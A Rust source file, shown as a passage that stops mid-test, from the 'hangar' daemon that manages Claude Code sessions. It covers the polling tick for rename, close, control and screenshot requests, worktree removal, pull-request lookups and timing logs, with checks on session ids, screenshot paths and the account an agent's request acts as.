//! The file protocol the `hangar` CLI and the Claude Code hooks speak, served by the daemon
//! on its tick the way the window serves it: renames, reported Claude session ids, close
//! requests, control requests and their replies, and the `sessions.json` heartbeat.
//!
//! Requests that change what is on screen go to an attached window; everything else is done
//! here.

use crate::agent;
use crate::daemon::{Daemon, Out, reply, sessions_in};
use hangar_core::accounts::{Pin, Resolver, Rules};
use hangar_core::config::{self, CloseRequest};
use hangar_core::control::{self, Action, Request};
use hangar_core::{git, logo, platform, session_links};
use hangar_proto::DaemonMessage;
use std::collections::HashSet;
use std::fs;
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::time::{Duration, Instant};

/// How often the daemon reads the request folders.
pub const TICK: Duration = Duration::from_millis(500);

/// How often starting sessions are read for Claude Code's prompt or trust dialog: each stage
/// of a start is seen this much after it draws, instead of up to a whole [`TICK`] later.
pub const FOLLOW_TICK: Duration = Duration::from_millis(100);

/// How often the worktrees are listed again, for each session's project and branch.
pub const GIT_REFRESH: Duration = Duration::from_secs(4);

/// How often every pull request is looked up again; a worktree with a new session is looked
/// up within [`PR_CHECK`].
pub const PR_REFRESH: Duration = Duration::from_secs(90);
const PR_CHECK: Duration = Duration::from_secs(2);

/// How often the Portless routes are read and their servers probed.
const SERVERS_REFRESH: Duration = Duration::from_secs(10);

/// How often each spare checkout is fetched and moved to its default branch, which bounds how
/// old the base of a worktree made from one can be.
const SPARE_REFRESH: Duration = Duration::from_secs(5 * 60);

/// How long a session asked to close by its own agent stays, so the agent reads the answer.
const CLOSE_GRACE: Duration = Duration::from_millis(600);

/// How often the tick logs the steps that were slow on average since the last log.
const TIMING_EVERY: Duration = Duration::from_secs(60);

/// The average a step must pass to be logged: the tick holds the daemon's lock in places, so
/// a slow step delays every client's keys and scrolls.
const SLOW_STEP: Duration = Duration::from_millis(15);

/// A single tick this long is logged at once with its steps, and a step that once took this
/// long shows in the minute's line whatever its average: a stall of seconds hides in an
/// average over a hundred quick ticks.
const SLOW_TICK: Duration = Duration::from_secs(1);

/// The time each step of the tick took since the last log. A step's name may carry a part of
/// it after a slash (`publish/survey`), timed inside the step itself.
#[derive(Default)]
pub struct TickTimes {
    since: Option<Instant>,
    ticks: u32,
    /// Each step's total and longest single time since the last log.
    spent: Vec<(&'static str, Duration, Duration)>,
    /// Each step's time in the tick under way.
    current: Vec<(&'static str, Duration)>,
}

impl TickTimes {
    pub(crate) fn add(&mut self, step: &'static str, took: Duration) {
        match self.spent.iter_mut().find(|(name, ..)| *name == step) {
            Some((_, total, peak)) => {
                *total += took;
                *peak = (*peak).max(took);
            }
            None => self.spent.push((step, took, took)),
        }
        match self.current.iter_mut().find(|(name, _)| *name == step) {
            Some((_, total)) => *total += took,
            None => self.current.push((step, took)),
        }
    }

    /// Closes a tick that took `took` in all: the line to log at once when it passed
    /// [`SLOW_TICK`], naming its steps that passed [`SLOW_STEP`], longest first.
    pub fn end_tick(&mut self, took: Duration) -> Option<String> {
        self.ticks += 1;
        let mut steps = std::mem::take(&mut self.current);
        if took < SLOW_TICK {
            return None;
        }
        steps.retain(|(_, spent)| *spent >= SLOW_STEP);
        steps.sort_by_key(|(_, spent)| std::cmp::Reverse(*spent));
        let steps: Vec<String> =
            steps.iter().map(|(name, spent)| format!("{name} {} ms", spent.as_millis())).collect();
        Some(format!("hangard: one tick took {} ms: {}", took.as_millis(), steps.join(", ")))
    }

    /// The log line once [`TIMING_EVERY`] has passed and some step averaged over
    /// [`SLOW_STEP`] or once took [`SLOW_TICK`]; the counts start over either way.
    pub fn report(&mut self, now: Instant) -> Option<String> {
        let since = *self.since.get_or_insert(now);
        if now.duration_since(since) < TIMING_EVERY || self.ticks == 0 {
            return None;
        }
        let ticks = self.ticks;
        let mut slow: Vec<(&str, Duration, Duration)> = self
            .spent
            .iter()
            .map(|(name, total, peak)| (*name, *total / ticks, *peak))
            .filter(|(_, average, peak)| *average >= SLOW_STEP || *peak >= SLOW_TICK)
            .collect();
        *self = TickTimes { since: Some(now), ..TickTimes::default() };
        if slow.is_empty() {
            return None;
        }
        slow.sort_by_key(|(_, average, _)| std::cmp::Reverse(*average));
        let steps: Vec<String> = slow
            .iter()
            .map(|(name, average, peak)| {
                format!("{name} {} ms (peak {} ms)", average.as_millis(), peak.as_millis())
            })
            .collect();
        Some(format!("hangard: slow tick, average over {ticks} ticks: {}", steps.join(", ")))
    }
}

/// Times the consecutive parts of one step: each [`Lap::end`] records the time since the
/// last one.
pub(crate) struct Lap(Instant);

impl Lap {
    pub(crate) fn start() -> Lap {
        Lap(Instant::now())
    }

    pub(crate) fn end(&mut self, times: &mut TickTimes, part: &'static str) {
        let now = Instant::now();
        times.add(part, now.duration_since(self.0));
        self.0 = now;
    }
}

/// Everything one tick does, in the window's order, timing each step into `times`.
pub fn tick(daemon: &Arc<Daemon>, times: &mut TickTimes) {
    let began = Instant::now();
    let step = |times: &mut TickTimes, name: &'static str, work: &mut dyn FnMut()| {
        let started = Instant::now();
        work();
        times.add(name, started.elapsed());
    };
    step(times, "shots", &mut || take_shots(daemon));
    step(times, "close requests", &mut || take_close_requests(daemon));
    step(times, "control requests", &mut || take_control_requests(daemon));
    step(times, "forwards", &mut || daemon.expire_forwards());
    step(times, "renames", &mut || take_renames_and_ids(daemon));
    step(times, "footers", &mut || daemon.refresh_footers());
    let started = Instant::now();
    daemon.publish_timed(times);
    times.add("publish", started.elapsed());
    step(times, "phone", &mut || {
        if let Some(phone) = daemon.phone() {
            phone.deliver(daemon);
        }
    });
    step(times, "code", &mut || daemon.code.maintain(daemon.code_sessions()));
    if let Some(line) = times.end_tick(began.elapsed()) {
        eprintln!("{line}");
    }
    if let Some(line) = times.report(Instant::now()) {
        eprintln!("{line}");
    }
}

/// Looks up the pull request of every worktree with a session, forever: all of them every
/// [`PR_REFRESH`], a new one as soon as it appears. Each lookup is a `gh` call per worktree,
/// asked of the account that answered for it last.
pub fn look_up_prs(daemon: &Arc<Daemon>) {
    let mut known: std::collections::HashMap<PathBuf, hangar_core::pr::Account> =
        Default::default();
    let mut asked: HashSet<PathBuf> = HashSet::new();
    let mut last = std::time::Instant::now();
    let mut first = true;
    loop {
        let wanted = daemon.pr_worktrees();
        let due = first || last.elapsed() >= PR_REFRESH;
        if due || wanted.iter().any(|w| !asked.contains(w)) {
            let accounts = hangar_core::pr::accounts();
            let scan = hangar_core::pr::scan_status(&wanted, &accounts, &known);
            known.extend(scan.answered_by);
            known.retain(|w, _| wanted.contains(w));
            daemon.set_prs(&wanted, scan.prs);
            asked = wanted.into_iter().collect();
            last = std::time::Instant::now();
            first = false;
        }
        std::thread::sleep(PR_CHECK);
    }
}

/// Reads Portless's routes and probes each server, forever.
pub fn read_servers(daemon: &Arc<Daemon>) {
    loop {
        let mut routes = hangar_core::portless::read();
        for (_, route) in &mut routes {
            route.alive = hangar_core::portless::answers(route.port);
        }
        daemon.set_routes(routes);
        std::thread::sleep(SERVERS_REFRESH);
    }
}

fn ids_written_in(dir: &Path) -> HashSet<String> {
    let Ok(entries) = fs::read_dir(dir) else { return HashSet::new() };
    entries.flatten().filter_map(|entry| entry.file_name().into_string().ok()).collect()
}

/// The conversation id a session's hook reported, when it is safe on a command line (see
/// `pane::is_safe_conversation_id`). Anything else could carry shell text or a flag into the
/// command that resumes the session, so it is dropped. Claude Code's ids are UUIDs, but the
/// check is the same for every agent, so a short id a test or an older hook wrote still works.
pub fn reported_session(text: &str) -> Option<String> {
    let id = text.trim();
    hangar_core::pane::is_safe_conversation_id(id).then(|| id.to_string())
}

/// `hangar rename` and the hook that reports Claude Code's session id.
fn take_renames_and_ids(daemon: &Daemon) {
    let renamed = ids_written_in(config::rename_dir());
    let reported = ids_written_in(config::session_id_dir());
    if renamed.is_empty() && reported.is_empty() {
        return;
    }
    let mut inner = daemon.lock();
    let mut changed = false;
    for entry in inner.sessions.iter_mut() {
        let id = entry.record.id.clone();
        if renamed.contains(&id) {
            let file = config::rename_dir().join(&id);
            if let Ok(name) = fs::read_to_string(&file) {
                let name = name.trim().to_string();
                entry.record.name = (!name.is_empty()).then_some(name);
                changed = true;
            }
            let _ = fs::remove_file(&file);
        }
        if reported.contains(&id) {
            let file = config::session_id_dir().join(&id);
            if let Ok(text) = fs::read_to_string(&file) {
                let session = reported_session(&text);
                if session.is_none() && !text.trim().is_empty() {
                    eprintln!("hangard: session {id} reported an id that is not one; ignored");
                } else if entry.record.claude_session != session {
                    entry.record.claude_session = session;
                    // After /clear the old conversation's file is no longer this session's.
                    entry.transcript = None;
                    changed = true;
                }
            }
            let _ = fs::remove_file(&file);
        }
    }
    if changed {
        inner.persist();
    }
}

/// `hangar shot`: the window photographs itself, so the request waits for one.
fn take_shots(daemon: &Daemon) {
    let Some(window) = daemon.window() else { return };
    let dir = config::shot_dir();
    let Ok(entries) = fs::read_dir(&dir) else { return };
    let shots = config::state_dir().join("shots");
    let worktrees: Vec<PathBuf> =
        daemon.lock().sessions.iter().map(|e| e.record.cwd.clone()).collect();
    let temp = std::env::temp_dir();
    for entry in entries.flatten() {
        let request = entry.path();
        if request.extension().is_some_and(|e| e == SHOT_REFUSED) {
            continue;
        }
        let Ok(asked) = fs::read_to_string(&request) else { continue };
        let target = PathBuf::from(asked.lines().next().unwrap_or_default().trim());
        let _ = fs::remove_file(&request);
        if shot_allowed(&target, &[&shots, &temp], &worktrees) {
            let _ = window.send(Out::message(DaemonMessage::Shot { target }));
        } else if !target.as_os_str().is_empty() {
            // `hangar shot` waits for this answer instead of timing out.
            let why = format!(
                "Hangar guarda capturas solo como .png en {}, en {} o dentro de la carpeta de una sesión; no en {}",
                shots.display(),
                temp.display(),
                target.display()
            );
            let _ = fs::write(request.with_extension(SHOT_REFUSED), why);
            eprintln!("hangard: refused a picture at {}", target.display());
        }
    }
}

/// The extension of the answer `hangar shot` reads when a picture was refused.
pub const SHOT_REFUSED: &str = "refused";

/// Whether the window may write a picture at `target`: a `.png` by an absolute path with no
/// `..`, in one of the `folders` (the state's `shots`, the system's temporary folder) or inside
/// a session's worktree. A request file is all anyone needs to send one, so it must not be a
/// way to overwrite any file the user owns.
fn shot_allowed(target: &Path, folders: &[&Path], worktrees: &[PathBuf]) -> bool {
    use std::path::Component;
    let png = target.extension().is_some_and(|e| e.eq_ignore_ascii_case("png"));
    let plain = target.is_absolute()
        && !target.components().any(|c| matches!(c, Component::ParentDir | Component::CurDir));
    png && plain
        && (folders.iter().any(|f| target.starts_with(f))
            || worktrees.iter().any(|w| target.starts_with(w)))
}

fn take_close_requests(daemon: &Arc<Daemon>) {
    let dir = config::close_dir();
    for id in ids_written_in(&dir) {
        let file = dir.join(&id);
        let text = fs::read_to_string(&file).unwrap_or_default();
        let _ = fs::remove_file(&file);
        let cwd = daemon.lock().entry(&id).map(|e| e.record.cwd.clone());
        let Some(cwd) = cwd else {
            answer_close(&id, false, "this session is no longer in Hangar");
            continue;
        };
        match CloseRequest::decode(&text) {
            Some(CloseRequest::Session) => {
                answer_close(
                    &id,
                    true,
                    "Closing this session. Its Claude transcript is kept; the worktree stays.",
                );
                close_soon(daemon, vec![id]);
            }
            Some(CloseRequest::Worktree { force }) => close_worktree(daemon, id, cwd, force),
            None => answer_close(&id, false, &format!("unknown request: {}", text.trim())),
        }
    }
}

fn answer_close(id: &str, done: bool, message: &str) {
    if let Err(e) = config::write_close_reply(id, done, message) {
        eprintln!("hangard: could not answer the close request of {id}: {e}");
    }
}

fn close_soon(daemon: &Arc<Daemon>, ids: Vec<String>) {
    let daemon = daemon.clone();
    background("close", move || {
        std::thread::sleep(CLOSE_GRACE);
        for id in ids {
            let _ = daemon.close(&id);
        }
    });
}

/// A worktree that may be removed: its repository, its folder and the branch it holds.
struct Removal {
    repo: PathBuf,
    cwd: PathBuf,
    branch: String,
}

/// The worktree a session runs in, or why Hangar never removes it.
fn removal_of(daemon: &Daemon, cwd: PathBuf) -> Result<Removal, String> {
    let trees: Vec<_> = {
        let inner = daemon.lock();
        let pairs = inner.repos.iter().flat_map(|repo| {
            repo.worktrees.iter().map(move |tree| (repo.path.clone(), tree.clone()))
        });
        pairs.collect()
    };
    // git lists a worktree by its real path, which differs from the session's when a link
    // leads there, as `/tmp` does to `/private/tmp` on macOS; resolved outside the lock.
    let owner = trees
        .iter()
        .find(|(_, t)| t.path == cwd)
        .or_else(|| trees.iter().find(|(_, t)| platform::same_place(&t.path, &cwd)))
        .cloned();
    let Some((repo, tree)) = owner else {
        return Err("this folder is in no repository Hangar knows, so it cannot remove it".into());
    };
    if tree.is_main {
        return Err("this is the main checkout of the repository, not a worktree, and it is never removed. Use `hangar close` to close only the session".into());
    }
    let branch = tree.branch.filter(|b| b != "(detached)").unwrap_or_default();
    Ok(Removal { repo, cwd, branch })
}

/// Closes the sessions in the worktree and removes it, deleting its branch when it was merged.
fn remove(daemon: &Daemon, removal: &Removal, force: bool) -> Result<String, String> {
    let ids = sessions_in(&daemon.lock(), &removal.cwd);
    for id in ids {
        let _ = daemon.close(&id);
    }
    let message = git::remove_worktree(&removal.repo, &removal.cwd, force)
        .map_err(|e| format!("could not remove the worktree: {e}"))?;
    let gone =
        !removal.branch.is_empty() && git::delete_branch_if_merged(&removal.repo, &removal.branch);
    Ok(format!("{message} (branch deleted: {gone})"))
}

/// Closes the sessions in a worktree and deletes it, once git says nothing would be lost,
/// for the agent that asked: it hears the answer first, then has a moment to read it.
fn close_worktree(daemon: &Arc<Daemon>, id: String, cwd: PathBuf, force: bool) {
    let removal = match removal_of(daemon, cwd) {
        Ok(removal) => removal,
        Err(reason) => return answer_close(&id, false, &reason),
    };
    let daemon = daemon.clone();
    background("close worktree", move || {
        if let git::CloseVerdict::Refused(reason) = git::check_worktree_close(&removal.cwd, force) {
            return answer_close(&id, false, &reason);
        }
        let ids = sessions_in(&daemon.lock(), &removal.cwd);
        answer_close(
            &id,
            true,
            &format!(
                "Closing {} session(s) and removing the worktree {}. Claude transcripts are kept.",
                ids.len(),
                removal.cwd.display()
            ),
        );
        std::thread::sleep(CLOSE_GRACE);
        match remove(&daemon, &removal, force) {
            Ok(message) => eprintln!("hangard: {message}"),
            Err(e) => eprintln!("hangard: {e}"),
        }
    });
}

/// A client's "Eliminar worktree" for a session: the same checks as an agent's, answered with
/// `done` once the worktree is gone or refused. Git runs on a thread of its own.
pub fn remove_worktree(
    daemon: &Arc<Daemon>,
    session: &str,
    force: bool,
    done: impl FnOnce(Result<String, String>) + Send + 'static,
) {
    let cwd = daemon.lock().entry(session).map(|e| e.record.cwd.clone());
    let Some(cwd) = cwd else { return done(Err(control::NOT_FOUND_SESSION.into())) };
    let removal = match removal_of(daemon, cwd) {
        Ok(removal) => removal,
        Err(reason) => return done(Err(reason)),
    };
    let daemon = daemon.clone();
    background("remove worktree", move || {
        if let git::CloseVerdict::Refused(reason) = git::check_worktree_close(&removal.cwd, force) {
            return done(Err(reason));
        }
        done(remove(&daemon, &removal, force));
    });
}

/// Picks up what agents asked for with `hangar show`, `send`, `new` and the rest.
fn take_control_requests(daemon: &Arc<Daemon>) {
    let Ok(entries) = fs::read_dir(control::requests_dir()) else { return };
    let mut requests = Vec::new();
    for entry in entries.flatten() {
        let path = entry.path();
        let Some(name) = path.file_name().and_then(|n| n.to_str()) else { continue };
        // A dot name is a request still being written.
        let Some(id) = name.strip_suffix(".json").filter(|_| !name.starts_with('.')) else {
            continue;
        };
        let id = id.to_string();
        let text = fs::read_to_string(&path);
        let _ = fs::remove_file(&path);
        match text.ok().and_then(|t| serde_json::from_str::<Request>(&t).ok()) {
            Some(request) => requests.push(request),
            None => reply(&id, false, "pedido ilegible"),
        }
    }
    if requests.is_empty() {
        return;
    }
    let daemon = daemon.clone();
    // Checking an account reads `/proc` and may run git, and some actions run git too.
    background("requests", move || {
        let base = daemon.lock().config.chats_dir.clone();
        let mut resolver: Option<Resolver> = None;
        for mut request in requests {
            let pane = request.caller.as_deref().and_then(|pane| {
                let inner = daemon.lock();
                let entry = inner.entry(pane)?;
                let root = entry
                    .live
                    .as_ref()
                    .filter(|live| !live.exited.load(std::sync::atomic::Ordering::Acquire))
                    .and_then(|live| u32::try_from(live.pid).ok());
                let agent = hangar_core::pane::runs_agent(entry.record.run.as_deref());
                Some((agent, root, entry.record.cwd.clone()))
            });
            // Once the pane's agent exits, the shell left behind is the user's again.
            let pane = pane.map(|(agent, root, cwd)| {
                let processes = hangar_core::platform::process::system();
                (agent && hangar_core::accounts::pane_agent_running(&processes, root), cwd)
            });
            if let (Some(caller), Some((true, cwd))) = (request.caller.clone(), &pane) {
                let resolver = resolver.get_or_insert_with(Resolver::system);
                request.account = caller_account(&request, true, || {
                    resolver.account_of(&caller, cwd).dir().to_path_buf()
                });
            }
            if request.account.is_some() && resolver.is_none() {
                resolver = Some(Resolver::system());
            }
            let mut visible = None;
            if let (Some(resolver), true) = (&resolver, request.account.is_some()) {
                let folder = request
                    .action
                    .session()
                    .and_then(|s| daemon.lock().entry(s).map(|e| e.record.cwd.clone()));
                if !control::allowed(resolver, &request, folder.as_deref(), &base) {
                    reply(&request.id, false, request.action.not_found());
                    continue;
                }
                if matches!(request.action, Action::Detail { .. } | Action::Events { .. }) {
                    visible = Some(visible_to(&daemon, resolver, &request));
                }
            }
            run(&daemon, request, visible);
        }
    });
}

/// The account a request acts as. A request from a pane whose agent is still running acts as
/// that pane's account, whatever account it says it has, so an agent cannot claim to be the user or another
/// account by writing its own request. A request from anywhere else keeps the account it
/// carries: an empty terminal is the user's, and a request file written outside any pane cannot be
/// told from his (see `docs/decisions.md`).
pub fn caller_account(
    request: &Request,
    pane_runs_agent: bool,
    pane_account: impl FnOnce() -> PathBuf,
) -> Option<PathBuf> {
    match (request.caller.is_some(), pane_runs_agent) {
        (true, true) => Some(pane_account()),
        _ => request.account.clone(),
    }
}

/// Whether the window carries this out rather than the daemon.
pub fn for_window(action: &Action) -> bool {
    matches!(
        action,
        Action::Show { .. }
            | Action::Open { .. }
            | Action::Filter { .. }
            | Action::Present { .. }
            | Action::Raise { .. }
    )
}

/// The sessions the caller of `request` may see, for answers that list several.
fn visible_to(daemon: &Daemon, resolver: &Resolver, request: &Request) -> HashSet<String> {
    let sessions: Vec<(String, PathBuf)> = daemon
        .lock()
        .sessions
        .iter()
        .map(|e| (e.record.id.clone(), e.record.cwd.clone()))
        .collect();
    sessions
        .into_iter()
        .filter(|(id, cwd)| control::may_see(resolver, request, id, cwd))
        .map(|(id, _)| id)
        .collect()
}

/// Runs `work` on a thread of its own and answers request `id` with what it returns: the
/// answers that read a transcript, run git or ask a language server.
fn answer_later(
    id: String,
    name: &str,
    work: impl FnOnce() -> Result<String, String> + Send + 'static,
) {
    background(name, move || match work() {
        Ok(message) => reply(&id, true, &message),
        Err(message) => reply(&id, false, &message),
    });
}

fn run(daemon: &Arc<Daemon>, request: Request, visible: agent::Visible) {
    let id = request.id.clone();
    if hangar_core::ids::now_ms() > request.deadline_ms {
        return reply(&id, false, "se acabó el tiempo esperando la ventana");
    }
    if for_window(&request.action) {
        if let Some(session) = request.action.session()
            && daemon.lock().entry(session).is_none()
        {
            return reply(&id, false, control::NOT_FOUND_SESSION);
        }
        return daemon.forward(request);
    }
    let answer = |result: Result<String, String>| match result {
        Ok(message) => reply(&id, true, &message),
        Err(message) => reply(&id, false, &message),
    };
    match request.action {
        Action::Send { session, text, enter } => answer(daemon.type_text(&session, text, enter)),
        Action::Screen { session, lines } => answer(daemon.screen(&session, lines)),
        Action::Link { session, links } => answer(link(daemon, &session, &links)),
        Action::Pause { session, paused } => {
            answer(daemon.edit(&session, |r| r.paused = paused).map(|_| String::new()))
        }
        Action::Mark { session, unread } => {
            answer(daemon.edit(&session, |r| r.unread = unread).map(|_| String::new()))
        }
        Action::Rename { session, name } => {
            answer(daemon.edit(&session, |r| r.name = Some(name)).map(|_| String::new()))
        }
        Action::Close { session } => answer(
            daemon
                .closable(&session)
                .and_then(|_| daemon.close(&session))
                .map(|_| control::SESSION_CLOSED.to_string()),
        ),
        Action::Update { session } => {
            let cwd = daemon.lock().entry(&session).map(|e| e.record.cwd.clone());
            match cwd {
                None => answer(Err(control::NOT_FOUND_SESSION.into())),
                Some(cwd) => answer(
                    git::fast_forward(&cwd).map_err(|e| format!("No se pudo actualizar: {e}")),
                ),
            }
        }
        Action::AddProject { repo } => {
            let mut inner = daemon.lock();
            let added = inner.config.add_repo(&repo);
            if added.is_ok() {
                inner.config.save();
            }
            drop(inner);
            answer(added.map(|_| format!("agregué el proyecto {}", git::repo_name(&repo))))
        }
        Action::RemoveProject { repo } => {
            let mut inner = daemon.lock();
            let before = inner.config.repos.len();
            inner.config.repos.retain(|r| r != &repo);
            if inner.config.repos.len() == before {
                drop(inner);
                return answer(Err(control::NOT_FOUND_PROJECT.into()));
            }
            inner.config.icons.remove(&repo);
            let logo = inner.config.logos.remove(&repo);
            inner.config.save();
            if let Some(logo) = logo {
                logo::remove(&logo::dir(), &logo);
            }
            drop(inner);
            answer(Ok(String::new()))
        }
        Action::Icon { repo, icon, image } => answer(set_icon(daemon, &repo, &icon, image)),
        Action::SaveView { record } => {
            let mut inner = daemon.lock();
            inner.config.views.push(record);
            inner.config.save();
            drop(inner);
            answer(Ok(String::new()))
        }
        Action::New { id: pane, folder, repo, branch, name, prompt, background, account, run } => {
            if run.is_some() && folder.is_none() {
                return answer(Err(
                    "otro agente o una terminal vacía se abren en una carpeta (--dir)".into(),
                ));
            }
            let agent = hangar_core::pane::runs_agent(run.as_deref());
            if !agent && prompt.is_some() {
                return answer(Err("una terminal vacía no recibe --prompt".into()));
            }
            let folder = match (folder, repo, branch) {
                (Some(folder), _, _) => folder,
                (None, Some(repo), Some(_)) if !repo.is_dir() => {
                    return answer(Err(control::NOT_FOUND_PROJECT.into()));
                }
                (None, Some(repo), Some(branch)) => {
                    let workspaces = daemon.lock().config.workspaces_dir.clone();
                    match git::add_worktree(&repo, &workspaces, &branch) {
                        Ok(path) if hangar_core::ids::now_ms() > request.deadline_ms => {
                            return answer(Err(format!(
                                "se acabó el tiempo: el worktree quedó en {} sin sesión",
                                path.display()
                            )));
                        }
                        Ok(path) => {
                            refill_spare(repo, workspaces);
                            path
                        }
                        Err(e) => return answer(Err(format!("no pude crear el worktree: {e}"))),
                    }
                }
                _ => return answer(Err("falta la carpeta o el proyecto y la rama".into())),
            };
            let home = config::home();
            let pin = Pin::for_profile(&Rules::load(&home), &account, &home);
            let opened = daemon.open_prompted(pane, folder, name, Some(pin), run, prompt);
            // An empty terminal has no Claude Code to wait for. An agent may name any folder,
            // so only one Hangar made gets its trust dialog answered.
            if let (Ok(opened), true) = (&opened, agent) {
                daemon.follow(&opened.pane, opened.typed.clone(), true);
            }
            if let (Ok(opened), false) = (&opened, background) {
                daemon.show_on_window(&opened.pane, request.caller.clone(), request.deadline_ms);
            }
            answer(opened.and_then(crate::daemon::Opened::answer))
        }
        Action::Detail { sessions } => answer(agent::detail(daemon, &sessions, &visible)),
        Action::Events { since_ms, wait_ms } => {
            let (daemon, deadline) = (daemon.clone(), request.deadline_ms);
            answer_later(id.clone(), "events", move || {
                Ok(agent::events(&daemon, since_ms, wait_ms, deadline, &visible))
            })
        }
        Action::Pr { session } => answer(agent::pr(daemon, &session)),
        Action::Media { session } => {
            let daemon = daemon.clone();
            answer_later(id.clone(), "media", move || agent::media(&daemon, &session))
        }
        Action::Tasks { session } => {
            let daemon = daemon.clone();
            answer_later(id.clone(), "tasks", move || agent::tasks(&daemon, &session))
        }
        Action::Review { session, base } => {
            let daemon = daemon.clone();
            answer_later(id.clone(), "review", move || agent::review(&daemon, &session, &base))
        }
        Action::Definition { session, path, line, column } => {
            let daemon = daemon.clone();
            answer_later(id.clone(), "definition", move || {
                agent::definition(&daemon, &session, &path, line, column)
            })
        }
        Action::SetState { session, state } => answer(agent::set_state(daemon, &session, &state)),
        Action::Snooze { session, until_ms } => answer(agent::snooze(daemon, &session, until_ms)),
        Action::RemoveWorktree { session, force } => {
            let id = id.clone();
            remove_worktree(daemon, &session, force, move |result| match result {
                Ok(message) => reply(&id, true, &message),
                Err(message) => reply(&id, false, &message),
            })
        }
        Action::Wake { session } => answer(agent::wake(daemon, &session)),
        Action::DeleteView { name, project, more_projects } => {
            let named =
                config::ViewRecord { project, more_projects, ..config::ViewRecord::default() };
            answer(agent::delete_view(daemon, &name, &named.chosen_projects()))
        }
        Action::Outside { session, program } => answer(agent::outside(daemon, &session, &program)),
        Action::Quiet { on, until_ms } => answer(Ok(agent::quiet(daemon, on, until_ms))),
        Action::Lid { on } => answer(daemon.set_lid(on)),
        Action::Unknown => answer(Err("este hangard no conoce ese pedido".into())),
        Action::Show { .. }
        | Action::Open { .. }
        | Action::Filter { .. }
        | Action::Present { .. }
        | Action::Raise { .. } => {}
    }
}

/// `hangar icon`: an image is checked and kept as the project's logo before the config
/// names it, so a refused picture changes nothing.
fn set_icon(
    daemon: &Daemon,
    repo: &Path,
    icon: &str,
    image: Option<PathBuf>,
) -> Result<String, String> {
    if !daemon.lock().config.repos.iter().any(|r| r == repo) {
        return Err(control::NOT_FOUND_PROJECT.into());
    }
    let logo = image.as_deref().map(|image| logo::install(repo, image)).transpose()?;
    let set = logo.is_some();
    let mut inner = daemon.lock();
    let unused = inner.config.apply_icon(repo, icon, logo);
    inner.config.save();
    drop(inner);
    if let Some(unused) = unused {
        logo::remove(&logo::dir(), &unused);
    }
    Ok(match set {
        true => format!("logo de {} cambiado", git::repo_name(repo)),
        false => String::new(),
    })
}

fn link(daemon: &Daemon, session: &str, links: &[String]) -> Result<String, String> {
    let mut inner = daemon.lock();
    let entry = inner.entry_mut(session).ok_or(control::NOT_FOUND_SESSION)?;
    let mut added = Vec::new();
    for link in links {
        let Some(parsed) = session_links::parse(link) else { continue };
        if session_links::remember(&mut entry.record.links.attached, link) {
            added.push(parsed.label());
        }
    }
    if added.is_empty() {
        return Ok("esta sesión ya tenía esos links".into());
    }
    inner.persist();
    Ok(format!("agregué a esta sesión: {}", added.join(", ")))
}

/// Makes `repo`'s next spare checkout off the caller's thread, after a worktree used one up or
/// was made without one.
pub fn refill_spare(repo: PathBuf, workspaces: PathBuf) {
    background("spare", move || {
        if let Err(e) = git::prepare_spare(&repo, &workspaces) {
            eprintln!("hangard: no spare worktree for {}: {e:#}", repo.display());
        }
    });
}

/// Keeps every spare checkout on its repository's newest default branch, forever.
pub fn keep_spares(daemon: &Arc<Daemon>) {
    loop {
        let (repos, workspaces) = {
            let inner = daemon.lock();
            (inner.config.repos.clone(), inner.config.workspaces_dir.clone())
        };
        for repo in repos.iter().filter(|r| git::has_spare(r, &workspaces)) {
            if let Err(e) = git::prepare_spare(repo, &workspaces) {
                eprintln!("hangard: the spare worktree of {} is stale: {e:#}", repo.display());
            }
        }
        std::thread::sleep(SPARE_REFRESH);
    }
}

/// Runs `work` on its own thread so the tick never waits for git.
pub fn background(name: &str, work: impl FnOnce() + Send + 'static) {
    if let Err(e) = std::thread::Builder::new().name(format!("hangard {name}")).spawn(work) {
        eprintln!("hangard: could not start {name}: {e}");
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn the_tick_logs_the_steps_that_averaged_over_the_limit_once_a_minute() {
        let start = Instant::now();
        let mut times = TickTimes::default();
        assert_eq!(times.report(start), None, "the first call only starts the clock");
        for took in [40, 40, 40, 80] {
            times.add("publish", Duration::from_millis(took));
            times.add("shots", Duration::from_millis(1));
            times.end_tick(Duration::from_millis(took + 1));
        }
        assert_eq!(times.report(start + Duration::from_secs(30)), None, "not a minute yet");
        assert_eq!(
            times.report(start + TIMING_EVERY).as_deref(),
            Some("hangard: slow tick, average over 4 ticks: publish 50 ms (peak 80 ms)")
        );
        assert_eq!(times.ticks, 0, "the counts start over after a log");
    }

    #[test]
    fn a_tick_whose_steps_stay_quick_logs_nothing() {
        let start = Instant::now();
        let mut times = TickTimes::default();
        times.report(start);
        times.add("publish", Duration::from_millis(2));
        assert_eq!(times.end_tick(Duration::from_millis(2)), None);
        assert_eq!(times.report(start + TIMING_EVERY), None);
    }

    #[test]
    fn one_stalled_tick_is_logged_at_once_with_the_sub_steps_that_took_the_time() {
        let mut times = TickTimes::default();
        times.add("shots", Duration::from_millis(1));
        times.add("publish/survey", Duration::from_millis(40));
        times.add("publish/sessions.json", Duration::from_millis(9_000));
        times.add("publish", Duration::from_millis(9_050));
        assert_eq!(
            times.end_tick(Duration::from_millis(9_060)).as_deref(),
            Some(
                "hangard: one tick took 9060 ms: publish 9050 ms, publish/sessions.json 9000 ms, \
                 publish/survey 40 ms"
            )
        );
        times.add("publish", Duration::from_millis(3));
        assert_eq!(times.end_tick(Duration::from_millis(3)), None, "the next tick starts clean");
    }

    #[test]
    fn a_single_stall_shows_in_the_minute_s_line_even_when_the_average_stays_low() {
        let start = Instant::now();
        let mut times = TickTimes::default();
        times.report(start);
        for took in std::iter::repeat_n(1, 119).chain([1_500]) {
            times.add("publish", Duration::from_millis(took));
            times.end_tick(Duration::from_millis(took));
        }
        assert_eq!(
            times.report(start + TIMING_EVERY).as_deref(),
            Some("hangard: slow tick, average over 120 ticks: publish 13 ms (peak 1500 ms)")
        );
    }

    #[test]
    fn a_picture_is_written_only_in_the_shots_folder_or_a_worktree() {
        let root = std::env::temp_dir().join("hangar-shot-rule");
        let shots = root.join("state").join("shots");
        let worktrees = [root.join("code").join("repo")];
        let temp = root.join("tmp");
        let ok = |p: PathBuf| shot_allowed(&p, &[&shots, &temp], &worktrees);
        assert!(ok(temp.join("shot.png")), "the system's temporary folder");
        assert!(ok(shots.join("1.png")));
        assert!(ok(worktrees[0].join("docs").join("shot.PNG")));
        assert!(!ok(root.join(".bashrc.png")), "outside both");
        assert!(!ok(shots.join("1.txt")), "only pictures");
